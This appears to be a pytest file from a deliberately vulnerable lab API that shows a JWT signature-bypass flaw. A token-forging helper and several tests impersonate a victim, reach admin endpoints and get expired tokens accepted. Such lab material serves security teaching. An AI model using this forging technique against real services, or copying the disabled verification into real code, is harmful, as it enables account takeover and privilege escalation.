"""
JWT signature verification disabled - full authentication bypass.

See docs/security/jwt-weakness.md for the full vulnerability write-up
(OWASP API Security Top 10 API2:2023, CWE-347).

Underlying weakness: app/core/security.py::decode_access_token()
"""

import time

import jwt


def forge_token(user_id: int, role: str = "user", **extra_claims) -> str:
    """
    Build a JWT signed with a key the server never provided to us - the
    attacker never sees the real SECRET_KEY and never calls /auth/login.
    """
    payload = {"sub": str(user_id), "role": role, **extra_claims}
    return jwt.encode(payload, key="attacker-does-not-know-real-secret", algorithm="HS256")


def test_garbage_token_is_still_rejected(client):
    """Baseline: a token that isn't a validly-structured JWT at all is rejected."""
    response = client.get(
        "/api/v1/users/me", headers={"Authorization": "Bearer not-a-real-jwt-at-all"}
    )
    assert response.status_code == 401


def test_forged_token_with_wrong_signing_key_impersonates_arbitrary_user_vulnerable(client):
    """
    VULNERABLE: an attacker who never logged in, and does not know
    SECRET_KEY, forges a token signed with an arbitrary key of their own
    choosing for a victim's known user id, and is fully authenticated as
    that victim.
    """
    client.post(
        "/api/v1/auth/register",
        json={"email": "victim@example.com", "full_name": "Victim", "password": "SuperSecret123"},
    )
    # In this lab, ids are sequential/guessable (see docs/security/bola.md) -
    # here we just read it back to know which id to target.
    legit_login = client.post(
        "/api/v1/auth/login", data={"username": "victim@example.com", "password": "SuperSecret123"}
    )
    legit_headers = {"Authorization": f"Bearer {legit_login.json()['access_token']}"}
    victim_id = client.get("/api/v1/users/me", headers=legit_headers).json()["id"]

    forged_token = forge_token(victim_id)

    response = client.get("/api/v1/users/me", headers={"Authorization": f"Bearer {forged_token}"})

    assert response.status_code == 200
    assert response.json()["email"] == "victim@example.com"


def test_forged_token_reaches_admin_endpoints_vulnerable(client):
    """
    VULNERABLE (critical impact): forging a token for a user id that is an
    admin in the database grants full admin API access with zero
    credentials - the JWT's own `role` claim is irrelevant, since
    authorization is (correctly) re-checked against the DB, but the
    *identity* itself was never verified.
    """
    client.post(
        "/api/v1/auth/register",
        json={"email": "admin-target@example.com", "full_name": "Admin Target", "password": "SuperSecret123"},
    )
    login = client.post(
        "/api/v1/auth/login",
        data={"username": "admin-target@example.com", "password": "SuperSecret123"},
    )
    headers = {"Authorization": f"Bearer {login.json()['access_token']}"}
    # Chains with the mass-assignment vulnerability to reach an admin
    # account (see docs/security/mass-assignment.md) - independent of the
    # JWT weakness under test here.
    client.put("/api/v1/users/me", json={"role": "admin"}, headers=headers)
    admin_id = client.get("/api/v1/users/me", headers=headers).json()["id"]

    forged_token = forge_token(admin_id, role="admin")

    response = client.get(
        "/api/v1/admin/users", headers={"Authorization": f"Bearer {forged_token}"}
    )

    assert response.status_code == 200


def test_forged_expired_token_is_still_accepted_vulnerable(client):
    """
    VULNERABLE: disabling signature verification also silently disables
    expiration checking, so a token whose `exp` is already in the past is
    still accepted.
    """
    client.post(
        "/api/v1/auth/register",
        json={"email": "expired@example.com", "full_name": "Expired", "password": "SuperSecret123"},
    )
    login = client.post(
        "/api/v1/auth/login", data={"username": "expired@example.com", "password": "SuperSecret123"}
    )
    headers = {"Authorization": f"Bearer {login.json()['access_token']}"}
    user_id = client.get("/api/v1/users/me", headers=headers).json()["id"]

    expired_token = forge_token(user_id, exp=int(time.time()) - 3600)

    response = client.get("/api/v1/users/me", headers={"Authorization": f"Bearer {expired_token}"})

    assert response.status_code == 200
